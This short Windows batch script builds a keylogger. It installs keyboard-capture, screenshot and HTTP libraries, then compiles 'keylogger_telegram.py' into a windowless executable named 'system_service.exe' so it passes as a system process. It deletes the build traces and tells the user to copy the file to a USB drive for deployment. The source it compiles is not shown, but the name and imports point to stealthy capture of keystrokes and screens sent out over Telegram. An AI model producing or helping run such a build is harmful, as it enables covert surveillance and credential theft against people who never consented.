@echo off
echo Installing required packages...
pip install keyboard pyautogui pillow pyinstaller pywin32 requests

echo Building executable...
pyinstaller --onefile --noconsole --name system_service --hidden-import=keyboard --hidden-import=pyautogui --hidden-import=PIL --hidden-import=win32gui --hidden-import=win32con --hidden-import=requests keylogger_telegram.py

echo Copying to current directory...
copy dist\system_service.exe .

echo Cleanup...
rmdir /s /q build
rmdir /s /q dist
del keylogger_telegram.spec

echo Build complete! Copy system_service.exe to USB drive.
pause
